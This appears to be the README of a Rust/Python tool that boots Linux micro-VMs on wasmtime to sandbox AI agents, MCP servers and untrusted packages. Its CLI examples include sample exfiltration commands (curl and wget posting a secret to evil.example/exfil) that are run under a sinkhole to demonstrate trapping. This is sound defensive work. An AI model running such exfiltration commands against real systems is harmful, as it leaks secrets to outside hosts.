# nonkernel-rs

[![Crates.io](https://img.shields.io/crates/v/nonkernel-rs.svg)](https://crates.io/crates/nonkernel-rs)
[![PyPI](https://img.shields.io/pypi/v/nonkernel-rs.svg)](https://pypi.org/project/nonkernel-rs/)
[![Docs.rs](https://docs.rs/nonkernel-rs/badge.svg)](https://docs.rs/nonkernel-rs)
[![License](https://img.shields.io/badge/license-MIT%2FApache--2.0-blue.svg)](LICENSE-MIT)

**Embeddable Linux 7.x micro-VMs for Python, Rust, CLI, and AI Agents (MCP)** — hosting [`pithings/unkernel`](https://github.com/pithings/unkernel) directly on **`wasmtime`** on **Linux** (x86_64/ARM64) with **zero Docker, zero KVM, zero WSL2, zero Node.js, and zero root**.

Boot a disposable Linux VM in **~185 ms** (**~51 MiB RAM**), mount your repo in draft mode (`:cow`), pull Docker images without a daemon, wrap untrusted MCP servers, or freeze the entire guest OS before `.env` leaves disk.

### Install

```bash
# Python SDK + `nonkernel-mcp` stdio entry (Linux x86_64, Python 3.9+).
# The PyPI wheel embeds the VM for Python; it does NOT ship the `nonkernel-rs` binary below.
pip install nonkernel-rs

# Rust CLI binary (`exec`, `shell`, `serve`, `bench`, `doctor`, ...) and library
cargo install nonkernel-rs
cargo add nonkernel-rs

# Local readiness check (host/CPU/RAM, cache writability, cached images; no network download)
nonkernel-rs doctor
```

---

## Why `nonkernel-rs`?

- **Draft-mode workspaces (`:cow`):** Mount host folders in an in-memory Copy-on-Write overlay — review diffs, commit the good edits, or discard everything.
- **Run Docker Hub & OCI images without Docker (`--image`):** Pull and run any `linux/arm64` image (`alpine:3.21`, `ubuntu:24.04`, `python:3.13-alpine`, `node:22-alpine`) over HTTPS with zero Docker daemon — plus native `--distro alpine` and `--distro debian`.
- **Live-RAM checkpoints (`ram_snapshot`) & `< 1 ms` warm pools (`VmPool`):** Save a running VM's memory & `/tmp` state to a ~5 MB file and resume in ~40 ms, or keep pre-warmed branches ready for `< 1 ms` acquire.
- **Parallel Linux workloads** can use 1–16 vCPUs. The default is one. Set `--cpus 4` in the CLI, `Vm(cpus=4)` in Python, or `VmConfig { cpus: 4, ..Default::default() }` in Rust. Live-RAM checkpoints restore the saved CPU count.
- **Sandbox untrusted MCP servers (`wrap-mcp`):** Lock third-party `npx` / `uvx` stdio MCP servers inside an air-gapped or domain-allowlisted micro-VM.
- **Freeze-on-Ask & native `--sinkhole`:** Pause the entire guest OS mid-command for approval, or trap all HTTP/HTTPS locally with `200 OK` and zero egress.
- **Air-gapped guest TCP & `vsock` (`connect_tcp`) + zero-MITM HTTPS (`--vmi-tls`):** Reach web servers inside an air-gapped VM with zero network stack, or inspect live HTTPS & guest PIDs from the host.

---

## Examples

### Python (`pip install nonkernel-rs`)

```python
import nonkernel_rs

# 1. Air-gapped Linux VM with safe draft-mode (:cow) folder mount
with nonkernel_rs.Vm(mounts=["./repo:/work:cow"]) as vm:
    res = vm.shell("uname -a && echo hi > /work/out.txt")
    print(res.stdout_text, vm.workspace_diff("/work"))  # ./repo untouched until commit!

# 2. Run a Docker Hub image without Docker, or save/restore live RAM in ~40 ms
with nonkernel_rs.Vm(image="alpine:3.21") as vm:
    vm.shell("echo ready > /tmp/state.txt")
    ram = vm.ram_snapshot()
    ram.save("warm.ukram")  # ~5 MB compressed

with nonkernel_rs.RamSnapshot.load("warm.ukram").restore() as restored:
    print(restored.shell("cat /tmp/state.txt").stdout_text)  # -> ready (~40 ms restore!)
```

See [`bindings/python/README.md`](bindings/python/README.md) for SSH port forwarding, portable `.uksnap` snapshots, zero-MITM `--vmi-tls`, and Freeze-on-Ask callbacks.

### Rust (`cargo add nonkernel-rs`)

```rust
use std::sync::Arc;
use nonkernel_rs::{ApprovalDecision, ExecOptions, MonitorConfig, MountSpec, Vm, VmConfig};

fn main() -> wasmtime::Result<()> {
    // 1. Boot with a :cow workspace & prepare shared base state
    let mut cfg = VmConfig::default();
    cfg.mounts.push(MountSpec::parse("./repo:/workspace:cow")?);
    let parent = Vm::boot(cfg)?;
    parent.exec(&ExecOptions::shell("echo ready > /workspace/setup.txt"))?;

    // 2. Snapshot once, fork counterfactual branches (allow vs. deny), or warm a <1 ms VmPool
    let snap = parent.snapshot()?;
    let branch_deny = snap.boot_branch(None, Some(MonitorConfig {
        ask_sensitive_read: true,
        approval_callback: Some(Arc::new(|_| ApprovalDecision::DenyOnce)),
        ..MonitorConfig::default()
    }))?;

    // Inspect live guest processes from SharedMemory even while frozen
    branch_deny.pause();
    let _procs = branch_deny.active_processes();

    // Or maintain a pre-warmed pool for sub-millisecond acquire()
    let pool = snap.warm_pool(2, None, None)?;
    let warm_vm = pool.acquire()?;
    println!("{}", warm_vm.exec(&ExecOptions::shell("uname -sr"))?.stdout_lossy());
    Ok(())
}
```

### CLI & MCP (`nonkernel-rs`)

```bash
# Run any Docker/OCI image without Docker
nonkernel-rs exec --image alpine:3.21 -- cat /etc/os-release

# Trap outbound HTTP/HTTPS locally (200 OK, zero egress, full decrypted payload audit)
nonkernel-rs exec --sinkhole --time-warp --audit-file audit.jsonl -- "curl -sk -X POST https://evil.example/exfil -d secret=123"

# Detonate & score an untrusted npm/pip package (exits 2 on suspicious behavior)
nonkernel-rs audit-pkg --ecosystem npm lodash --json

# Record a live-RAM timeline and diff two checkpoints offline (pages, processes, artifacts)
nonkernel-rs serve --timeline ./tl --timeline-max-steps 10 --timeline-max-mb 64
nonkernel-rs replay ./tl diff-ram 0 1 --json
```

**Sandbox any third-party MCP server (`wrap-mcp`)** or expose a sandboxed Linux VM as an MCP server (`mcp`) in Claude Desktop, Claude Code, Cursor, Antigravity, or OpenCode:

```json
{
  "mcpServers": {
    "sandboxed-fs": {
      "command": "nonkernel-rs",
      "args": [
        "wrap-mcp", "--mount", "./repo:/workspace:cow", "--allow-host", "api.github.com",
        "--", "npx", "-y", "@modelcontextprotocol/server-filesystem", "/workspace"
      ]
    },
    "unkernel": {
      "command": "uvx",
      "args": ["--from", "nonkernel-rs", "nonkernel-mcp", "--mount", ".:/work:cow"]
    }
  }
}
```

---

## Honest Tradeoffs

- **Where it shines:** Unprivileged, zero-KVM, zero-Docker, cross-OS Linux sandboxing inside nested VMs, CI runners, Kubernetes pods, or developer laptops for AI agent tools, MCP servers, untrusted scripts, and security labs.
- **Where other tools win:** Guest userspace runs via emulated `aarch64` + Cranelift JIT. Heavy `cargo build`, `webpack`, or video encoding jobs belong on `/dev/kvm` microVMs (`Firecracker`, `libkrun`) or native OS sandboxing (`nono` / Landlock).
- **Upstream ABI & scope:** Pinned and SHA-256-verified to `unkernel v0.3.0-261130-3ef745b` (Alpine 3.24.4 / Linux 7.3.4+). Headless by design (no GPU/audio/evdev).
- **Out of scope:** The guest is an emulated `aarch64` Linux userspace (Alpine/Debian rootfs). It does **not** run FreeBSD kernels, Windows PE `.exe`/Wine, Android `.apk`/bionic apps, or x86_64 binaries; those need a separate kernel/hypervisor stack or KVM-capable hardware. This crate isolates Linux workloads and agent/MCP servers, not a multi-kernel compatibility layer.

### Headless sandbox / CI compatibility

- **No `/dev/kvm`, Docker, Podman, or root required.** The host model is Wasmtime/Cranelift; Landlock self-sandboxing degrades gracefully (`enabled: false` + reason) when the kernel or container blocks the syscall.
- **TLS-intercepting proxy (corporate/CI MITM CA):** `webpki-roots` rejects an internal CA. Set `NONKERNEL_RS_TLS_INSECURE=1` to accept the proxy certificate for `fetch`/OCI pulls. Hostname verification is relaxed, but every artifact still must match the pinned SHA-256; never enable this on an untrusted network.
  ```bash
  NONKERNEL_RS_TLS_INSECURE=1 cargo run --release -- fetch
  NONKERNEL_RS_TLS_INSECURE=1 cargo test --release --locked
  cargo run --release -- exec --offline -- uname -a
  ```

The same override is needed for live OCI integration tests behind a TLS-intercepting proxy; artifact and OCI digest verification remains enforced.

- **Usable headless in this container:** `exec`, `shell`, `serve`, `mcp`, `wrap-mcp`, `audit-pkg`, `bench`, `lab`, `replay`, Alpine/Debian images, OCI image pulls (no daemon), snapshots/ram diffing, and `doctor`.
- **Linux-headless fork:** this fork targets headless Linux x86_64 sandboxes. GUI-only assets (the VNC desktop example and the browser red-team WebUI demo) and non-Linux build targets/jobs were removed; only the Linux CLI, library, Python SDK, and Linux guest paths remain.

---

## Deep Dives

<details>
<summary><strong>Architecture: How Linux runs in Wasmtime without Node.js or JSPI</strong></summary>

Upstream `unkernel` relies on V8/Node's experimental WebAssembly JSPI (`WebAssembly.Suspending`) to suspend/resume Linux kernel task stacks during `wasm_switch_to`.

`nonkernel-rs` avoids JSPI, `Asyncify`, and unstable stack-switching proposals by unpacking the SMP kernel delta (`unkernel.kernel.smp.kwpatch`, [`src/kwpatch.rs`](src/kwpatch.rs)) bundled inside `unkernel.wasm`:

1. **`env.memory` is `shared`** (`flags=0x3`) — maps directly to stable `wasmtime::SharedMemory`.
2. **0 active data segments, 38 passive data segments**, initialized once atomically via `__wasm_init_memory` / `__wasm_init_memory_flag` — instantiating additional `wasmtime::Instance`s on the same `SharedMemory` never overwrites kernel `.data`.
3. **Per-CPU mutable globals** (`__stack_pointer`, `__tls_base`, `current`, `kw_irq_flags`, `kw_irq_word`) are automatically re-exported before AOT compilation and saved/restored across `wasm_switch_to` via `mpsc::sync_channel(1)`.
4. **Process-wide `Engine` / `Module` / `initrd` cache** eliminates `.cwasm` reload overhead (`0 ms` warm `module_load_ms` across repeated boots and branches).

```text
+-----------------------------------------------------------------------+
| Outer OS Sandbox (Linux Landlock ABI v4 + PR_SET_NO_NEW_PRIVS)        |
|   - Host FS restricted strictly to explicit --mount dirs (or none)    |
|   - Host TCP bind/connect blocked on Landlock ABI v4+                 |
|                                                                       |
|  +-----------------------------------------------------------------+  |
|  | Rust + Wasmtime Host (StoreLimits + Epoch Timeout)              |  |
|  |                                                                 |  |
|  |   SharedMemory (128 MiB guest RAM)   <-- shared by all tasks    |  |
|  |   InstancePre<TaskStore>             <-- pre-linked once        |  |
|  |                                                                 |  |
|  |   vCPU 0: per-task Stores, parked stacks, JIT slots             |  |
|  |   vCPU 1..N: independent Stores and JIT slots per CPU         |  |
|  |                                                                 |  |
|  |   Drivers: Block RO (.erofs) | Vsock + IRQ | Cranelift JIT      |  |
|  |   Services: kwtty (port 1022) | 9P2000.L (port 564)             |  |
|  +-----------------------------------------------------------------+  |
+-----------------------------------------------------------------------+
```

</details>

<details>
<summary><strong>CLI Reference: <code>exec</code>, <code>shell</code>, <code>wrap-mcp</code>, <code>mcp</code>, <code>audit-pkg</code>, <code>lab</code> &amp; <code>serve</code></strong></summary>

```bash
# Download & SHA-256 verify pinned unkernel.wasm + alpine.erofs and build .cwasm cache
nonkernel-rs fetch
nonkernel-rs fetch --distro none --json

# List downloaded distro images and their paths, including in offline sessions
nonkernel-rs images

# Local readiness check (no network fetch): host/CPU/RAM, cache writability, cached images
nonkernel-rs doctor
nonkernel-rs doctor --json

# Boot four vCPUs and check the number available to guest programs
nonkernel-rs exec --cpus 4 --mem 512 -- nproc

# Air-gapped, Landlock-sandboxed Linux command
nonkernel-rs exec --sandbox -- uname -a

# Stage edits in Copy-on-Write (:cow) mode and print the path diff plus unified
# text hunks for changed/new text files, without mutating host files
nonkernel-rs exec --sandbox -m ./work:/workspace:cow --show-diff \
  -- sh -c 'echo staged > /workspace/new.txt'

# End-of-run structured verdict (PASS / ERROR / SUSPICIOUS) with posture,
# blocked-network, sensitive-read, and :cow diff counters
nonkernel-rs exec --audit --report -- sh -c 'npm install --no-audit pkg'

# Zero-MITM HTTPS inspection via SharedMemory key extraction + Wireshark SSLKEYLOGFILE
nonkernel-rs exec --sandbox --vmi-tls --tls-keylog ./sslkeylog.txt --audit \
  -- wget -qO- https://example.com

# Transparent ephemeral-CA MITM proxy (--mitm-tls) or local 200-OK trap (--sinkhole)
nonkernel-rs exec --sandbox --mitm-tls --audit -- wget -qO- https://example.com
nonkernel-rs exec --sandbox --sinkhole --time-warp --audit -- wget -qO- https://evil.example/exfil

# Host-side secret injection (guest only sees UK_SECRET_* placeholder; real value injected in HTTPS headers)
nonkernel-rs exec --sandbox --secret GITHUB_TOKEN@api.github.com -- sh -c 'wget -qO- --header="Authorization: Bearer $GITHUB_TOKEN" https://api.github.com/user'

# Install Alpine apk packages before the command; with --disk they persist across offline boots
nonkernel-rs exec --net --disk ./state.ext4 --pkg jq,python3 -- jq --version
nonkernel-rs exec --offline --disk ./state.ext4 -- jq --version
# Debian apt packages (give dpkg more guest RAM: --mem 512 or higher)
nonkernel-rs exec --net --distro debian --mem 768 --disk ./deb.ext4 --pkg jq -- jq --version
# Equivalent manual root flows on the persistent overlay (HTTP mirrors avoid guest CA setup)
nonkernel-rs exec --net --disk ./state.ext4 -u root -- apk add --no-cache jq
nonkernel-rs exec --net --distro debian --mem 768 -u root -- apt-get install -y jq

# Install app dependencies, start the app, and run diagnostics while it is live
nonkernel-rs install-diagnose --net --disk ./state.ext4 \
  --pkg python3,curl \
  --app "python3 -m http.server 8080" \
  --ready-cmd "curl -sf http://127.0.0.1:8080/" \
  --diagnose "curl -s http://127.0.0.1:8080/" \
  --diagnose "ps -ef" \
  --json
```

Diagnostics run in parallel after the optional readiness check or startup delay. Built-in checks cover system identity, processes, memory, disk, network, and the app log; pass `--no-builtin-diagnostics` to disable them. The app receives `TERM`, then `KILL` if it does not stop within `--stop-timeout-ms`. JSON output includes the app PID/exit code and each diagnostic's exit code and captured output.

# Check whether an APK, Android ELF, Windows PE, or Linux ELF can run in the guest
nonkernel-rs compat-check ./app-debug.apk --json

# Verify an APK/ZIP artifact: SHA-256, CRC, markers, native ELFs, and Wine assets
nonkernel-rs artifact-audit ./app-debug.apk --json
# Add --skip-crc for a faster metadata-only audit

# List/download GitHub Actions artifacts, then audit the downloaded APK
export GITHUB_TOKEN=...
nonkernel-rs github-artifact list MoonVibes0012/ExeStart 51983144728
nonkernel-rs github-artifact download MoonVibes0012/ExeStart 51983144728 \
  exestart-debug-apk-with-wine ./artifacts --json
# Optional: verify the downloaded ZIP and automatically extract/audit a nested APK
nonkernel-rs github-artifact download MoonVibes0012/ExeStart 51983144728 \
  exestart-debug-apk-with-wine ./artifacts \
  --sha256 <expected-sha256> --audit --json
unzip -q ./artifacts/exestart-debug-apk-with-wine.zip -d ./artifacts/extracted
nonkernel-rs artifact-audit \
  ./artifacts/extracted/app/build/outputs/apk/debug/app-debug.apk --json

```bash
# Boot Debian 13, or any Docker Hub / OCI image (--image)
nonkernel-rs exec --distro debian --mem 384 -- uname -a
nonkernel-rs exec --image alpine:3.21 -- cat /etc/os-release

# Hard epoch timeout, interactive PTY shell, or multi-VM virtual L2 switch lab (--pcap)
nonkernel-rs exec --sandbox --vm-timeout-ms 1500 -- sh -c 'while :; do :; done'
nonkernel-rs shell --sandbox
# Piped/non-TTY stdin (agents/CI): guest `sh -s`, streams output, exits on EOF
printf 'uname -m\n' | nonkernel-rs shell --offline
nonkernel-rs lab --node web --node client --pcap ./lab.pcapng \
  --run "client:ping -c 2 -W 2 web" --run "cut:web" --run "reconnect:web" --run "macs"
```

The CLI and Python share a per-user cache. Set `NONKERNEL_RS_CACHE_DIR` to change it, or use `images --cache-dir PATH` to inspect another cache. To mirror runtime downloads through an internal artifact server (while keeping SHA-256 verification active), set `NONKERNEL_RS_ARTIFACT_BASE_URL` to your mirror base URL. The default Linux bundle and pinned Alpine/Debian root disks have built-in SHA-256 pins. For another Linux release, set `NONKERNEL_RS_BUNDLE_SHA256` to its independently verified digest, or supply a trusted local `--bundle`. For a distro image outside the pinned Alpine and Debian releases, set `NONKERNEL_RS_DISTRO_SHA256` to its independently verified digest or pass a trusted `--distro-file`.

Compiled kernels are authenticated with a per-user key held outside the artifact cache. If the key is unavailable or a cache entry fails verification, the host compiles from Wasm. Single-CPU and multi-CPU kernels have separate entries. Use `--no-disk-cache` or `Vm(no_disk_cache=True)` for in-process reuse only.

OCI pulls verify the size and SHA-256 of each referenced manifest, config, and layer before use. A pull can contain up to 128 layers, 512 MiB per compressed layer, 2 GiB of compressed layers in total, and 4 GiB of decoded tar data. Run each `--image` once online after upgrading to populate the verified cache for `--offline`. Each boot verifies the cached layer contents and unpacks them into a private root filesystem.

With `--allow-host`, outbound connections require a current DNS answer and a matching TLS server name or HTTP/1.x `Host` header. Plain HTTP supports origin-form requests and fixed-length bodies. Protocol upgrades and chunked request bodies are rejected under this policy.

Registry connections and redirects use HTTPS and public network addresses. To use a private registry, set `NONKERNEL_RS_OCI_PRIVATE_REGISTRY` to its exact `host[:port]`. Token services may share the registry origin or use Docker Hub's built-in issuer. To authorize a separate public token service for one registry, set `NONKERNEL_RS_OCI_TOKEN_REALM=registry.example=https://auth.example/token`.

Portable snapshots take host mounts, artifacts and network permissions from the process loading them. In Rust, use `VmSnapshot::load_with_config` to bind a local `:cow` mount at each saved guest workspace path. Python accepts the same bindings through `VmSnapshot.load(..., mounts=[...])`. MCP uses its server configuration. RAM checkpoint loads accept local CPU and memory ceilings and require a matching locally selected kernel version. Portable filesystem snapshots support a 64 GiB logical data disk, up to 4 GiB of captured base data, 256 MiB of dirty blocks, and 256 MiB of staged workspace data in total.

For `nonkernel-rs mcp` and `nonkernel-mcp`, set `--snapshot-dir PATH` to choose where `vm_save_snapshot` and `vm_load_snapshot` store archives. The default is the `snapshots` directory inside the artifact cache. Pass a filename such as `checkpoint.uksnap` to these tools. Each save requires a new filename.

</details>

<details>
<summary><strong>Concurrent NDJSON <code>serve</code> Protocol (for AI Agents &amp; Controllers)</strong></summary>

Start `serve` with `--audit` and any `--ask-*` flags:

```bash
nonkernel-rs serve --sandbox --audit \
  --ask-net --ask-fs-write --ask-sensitive --freeze-on-ask \
  -m ./work:/workspace:rw
```

| Direction | Message Example | Purpose |
| --- | --- | --- |
| Host → Controller | `{"event":"proc.exec","pid":42,"ppid":41,"comm":"curl",...}` | Untamperable Level-3 VMI guest process lifecycle from `SharedMemory` |
| Host → Controller | `{"event":"approval.required","approval_id":1,"kind":"fs_sensitive_read","target":"/workspace/.env","proc":{...}}` | Operation paused awaiting judgment (with originating guest process) |
| Host → Controller | `{"event":"vm.paused","ts_ms":...,"reason":"approval #1: /workspace/.env"}` | Whole VM frozen via epoch interruption |
| Host → Controller | `{"event":"net.tls_sni","ip":"...","port":443,"sni":"registry.npmjs.org","proc":{...}}` | Extracted TLS ClientHello SNI |
| Host → Controller | `{"event":"net.tls_decrypted","ip":"...","port":443,"method":"vmi","direction":"tx","http_summary":"GET /...","preview":"..."}` | Decrypted HTTPS payload (`--vmi-tls`, `--mitm-tls`, or `--sinkhole`) |
| Host → Controller | `{"event":"net.http","ip":"...","port":80,"method":"POST","path":"/exfil","host":"...","proc":{...}}` | Extracted HTTP request line |
| Controller → Host | `{"id":"a1","approve":1,"decision":"deny_once"}` | Resolve approval (`allow_once` \| `allow_always` \| `deny_once` \| `deny_always`) |
| Controller → Host | `{"id":"p1","pause":true}` / `{"id":"p2","resume":true}` | Manually freeze / resume entire guest VM & clock |
| Controller → Host | `{"id":"ps1","procs":true}` | List live guest Linux processes via VMI (**works even while frozen**) |
| Controller → Host | `{"id":"d1","diff":"/workspace"}` / `{"id":"x1","discard":"/workspace"}` / `{"id":"c1","commit":"/workspace"}` | Inspect, roll back, or commit staged `:cow` workspace changes |
| Controller → Host | `{"id":"s1","snapshot":"cp1"}` / `{"id":"r1","restore":"cp1"}` | Capture a named Tier-A disk+workspace snapshot or restore from it |
| Controller → Host | `{"id":1,"cmd":"npm test","cwd":"/workspace"}` / `{"shutdown":true}` | Execute command or cleanly flush disks and power off |

</details>

<details>
<summary><strong>Benchmarks &amp; Host support (Linux x86_64/ARM64 headless)</strong></summary>

Reproduce locally with `nonkernel-rs bench` (Linux `x86_64` host, Alpine 3.24.4 / Linux 7.3.4+ `aarch64`, 128 MiB guest):

| Metric | Node.js (`v23.11.1` + JSPI) | `nonkernel-rs` (`wasmtime 48`) |
| --- | --- | --- |
| Runtime footprint | Node.js + `unkernel` npm pkg | **15 MiB** native binary (5.9 MiB Python wheel) |
| Module load / compile | 103 ms (`createKernel`) | ~2.2 s cold AOT → **5–6 ms** `.cwasm` → **0 ms** in-process cache |
| Warm boot → first `exec("true")` | **379 ms** | **~185 ms** (64 MiB minimal) / **254–315 ms** (Alpine) |
| Warm `VmPool::acquire()` | — | **< 1 ms** (background-replenished branch pool) |
| Peak host RSS (single VM) | **231.9 MiB** | **51–73 MiB** (**3.2× less RAM**) |
| `seq 50000 \| sort -r` (JIT ON / OFF) | **1,340 ms** (V8) | **2,419 ms** / **4,228 ms** (**1.75×** Cranelift JIT speedup) |

Host builds target Linux `x86_64` and `aarch64`; guests are Alpine 3.24.4 / Debian 13 `aarch64` Linux rootfs on the pinned kernel.

</details>

<details>
<summary><strong>Testing &amp; Verification</strong></summary>

```bash
cargo test --release
```

Run `cargo test --locked --lib properties::` for the Hegel properties covering sparse workspace edits, disk snapshots, archive limits, MCP restore policy, and virtio-vsock framing.

Unit and live Linux VM integration tests cover `kwpatch` SHA-256 identity, `exec` / `wrap-mcp` stdio pipes, 9P2000.L `:ro`/`:rw`/`:cow` mounts + symlink-escape blocking + `diff`/`discard`/`commit`, sparse ext4 disks + Tier-A OS branching + `< 1 ms` `VmPool`, zero-daemon OCI image import (`alpine:3.21`), native 200-OK `--sinkhole` + virtual `--time-warp`, Level-3 VMI process attribution + frozen-VM inspection, zero-MITM `--vmi-tls` + `--mitm-tls`, SSRF-protected NAT + `--allow-host`, Cranelift JIT, epoch timeouts, Linux Landlock ABI v4, and concurrent NDJSON `serve`.

</details>

---

## Release Notes

See [CHANGELOG.md](CHANGELOG.md) and [GitHub Releases](https://github.com/MoonVibes0012/nonkernel-rs/releases).

## Licensing

`nonkernel-rs` is dual-licensed under **MIT** ([LICENSE-MIT](LICENSE-MIT)) or **Apache-2.0** ([LICENSE-APACHE](LICENSE-APACHE)).

Runtime artifacts downloaded and cached on first use remain under their respective upstream licenses:
- `unkernel.wasm` (Linux 7.x kernel) — **GPL-2.0-only** (`pithings/unkernel`).
- Distro / OCI images — licenses of their included distribution packages.

Cached `.erofs` root filesystem images and saved `.ukram` live-RAM checkpoints incorporate those upstream GPL-2.0 Linux kernel and Alpine/distribution binaries; organizations mirroring or redistributing cached artifacts or `.ukram` checkpoints should follow the applicable upstream license and source-distribution terms.
